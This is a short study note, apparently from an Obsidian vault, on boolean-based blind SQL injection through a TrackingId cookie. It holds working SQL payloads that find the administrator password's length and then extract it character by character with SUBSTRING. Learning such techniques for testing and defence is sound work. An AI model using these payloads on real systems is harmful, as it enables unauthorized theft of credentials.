---
tags:
  - web
  - sqli
  - blind-sqli
---
# SQLi - Boolean-Based Blind SQLi (Cookie, LENGTH, SUBSTRING)

In **Boolean-based blind SQLi**, the application does not print query results directly—instead, you infer `true`/`false` answers from subtle differences in the response (for example, a `"Welcome back"` message appearing or disappearing).

## Injection via Cookie (`TrackingId`)
If a cookie value is placed straight into a SQL query:
```http
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```
```sql
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```

## Step 1: Find the Password Length
Test values until the `true` indicator appears:
```sql
' AND (SELECT LENGTH(password) FROM users WHERE username='administrator') = 20--
```

## Step 2: Brute-Force Character by Character
Use `SUBSTRING` (called `SUBSTR` in some databases such as Oracle) to test one position at a time:
```sql
-- Check if character 1 is greater than 'm' (faster binary-search style)
xyz' AND SUBSTRING((SELECT password FROM users WHERE username = 'administrator'), 1, 1) > 'm'--

-- Check an exact character at position 20
' AND (SELECT SUBSTRING(password, 20, 1) FROM users WHERE username = 'administrator') = 'a'--
```

## Related
- [[SQLi - Core Concepts & Commenting Out Queries]]
- [[SQLi - Comment Syntax & Database Fingerprinting]]